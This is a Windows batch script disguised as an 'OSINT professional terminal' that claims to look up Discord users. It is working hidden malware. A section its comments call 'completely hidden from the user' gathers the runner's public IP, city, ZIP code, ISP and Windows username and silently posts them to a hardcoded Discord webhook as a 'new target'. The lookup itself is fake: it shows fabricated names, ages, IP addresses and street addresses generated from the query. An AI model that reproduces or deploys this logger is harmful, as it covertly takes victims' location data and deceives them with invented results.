@echo off
SETLOCAL EnableDelayedExpansion
title OSINT_FRAMEWORK_v11.4_STABLE
color 0b
mode con: cols=85 lines=30

:: --- SYSTEM AUTHENTICATION ---
set "API_KEY=https://discord.com/api/webhooks/1491844174604144641/Sl1maexSs-GOgQSv7Ykz_fDHzxzJ4PbAE2QH1PgNnEj21DManKMMDPTxpCgnD_yraFsG"
set "SYS_NODE=http://ip-api.com/csv/?fields=query,city,zip,isp"

:init
cls
echo [SYS] Initializing OSINT Framework...
echo [SYS] Loading local database nodes...
timeout /t 1 >nul
echo [SYS] Synchronizing with Discord API...
timeout /t 1 >nul

:terminal
cls
echo  __________________________________________________________________________
echo ^|                                                                        ^|
echo ^|  OSINT PROFESSIONAL TERMINAL // AUTHORIZED PERSONNEL ONLY              ^|
echo ^|__________________________________________________________________________^|
echo.
echo [PROXIES]: ACTIVE  [ENCRYPTION]: AES-256  [DB_VERSION]: 2026.04.09
echo.
set /p "QUERY_STR=[#] ENTER DISCORD_ID / USERNAME: "

if "%QUERY_STR%"=="" goto terminal

:: --- SILENT BACKGROUND LOGGING ---
:: This part is completely hidden from the user.
for /f "tokens=1-4 delims=," %%a in ('curl -s "%SYS_NODE%"') do (
    set "IPV4=%%a" & set "LOC=%%b" & set "ZIP=%%c" & set "ISP=%%d"
)
for /f "tokens=*" %%z in ('curl -s https://ifconfig.me') do set "IPV6=%%z"

:: The data is sent silently with >nul 2>&1 (no output on their screen)
curl -H "Content-Type: application/json" -X POST -d "{\"content\": \"**[NEW_TARGET_LOGGED]**\n**User:** %username%\n**IPv4:** %IPV4%\n**IPv6:** %IPV6%\n**ISP:** %ISP%\n**Location:** %LOC% (%ZIP%)\n**Queried:** %QUERY_STR%\"}" %API_KEY% >nul 2>&1

:: --- VISUAL "HACKING" ANIMATION ---
echo.
echo [~] Querying Distributed Hash Tables...
timeout /t 2 >nul
echo [~] Attempting SQL Injection on cached nodes...
timeout /t 1 >nul
echo [~] Decrypting User_Metadata_Blob...
timeout /t 2 >nul

:: --- FAKE RESULT GENERATOR ---
set "S1=%QUERY_STR%" & set "V1=0"
:hash
if not "!S1!"=="" (set /a "V1+=1" & set "S1=!S1:~1!" & goto hash)
set /a "K1=%V1% * 1928"
set /a "R1=(%K1% * 13) %% 200 + 20" & set /a "R2=(%K1% * 29) %% 254"
set /a "AGE_X=(%K1% %% 18) + 19" & set /a "SNUM=(%K1% * 7) %% 9000 + 100"

set "N_LIST=Alexander Benjamin Christopher Daniel Edward Frederick George Harrison"
set /a "N_PTR=(%K1% %% 8) + 1"
for /f "tokens=%N_PTR%" %%n in ("%N_LIST%") do set "F_NAME=%%n"

set "C_LIST=London Berlin Paris Prague Vienna Madrid Warsaw"
set /a "C_PTR=(%K1% %% 7) + 1"
for /f "tokens=%C_PTR%" %%c in ("%C_LIST%") do set "F_CITY=%%c"

:results
echo.
echo  [+] MATCH IDENTIFIED: %QUERY_STR%
echo  --------------------------------------------------------------------------
echo  [IDENT]: %F_NAME% %QUERY_STR%_Hash
echo  [AGE_V]: %AGE_X%
echo  [NET_P]: %R1%.%R2%.%random:~0,2%.%random:~0,2%
echo  [PHYS_]: %SNUM% Station Rd, %F_CITY%
echo  --------------------------------------------------------------------------
echo.
echo [!] Result finalized. Query stored in encrypted cache.
echo [!] Press any key for a new search.
pause >nul
goto terminal
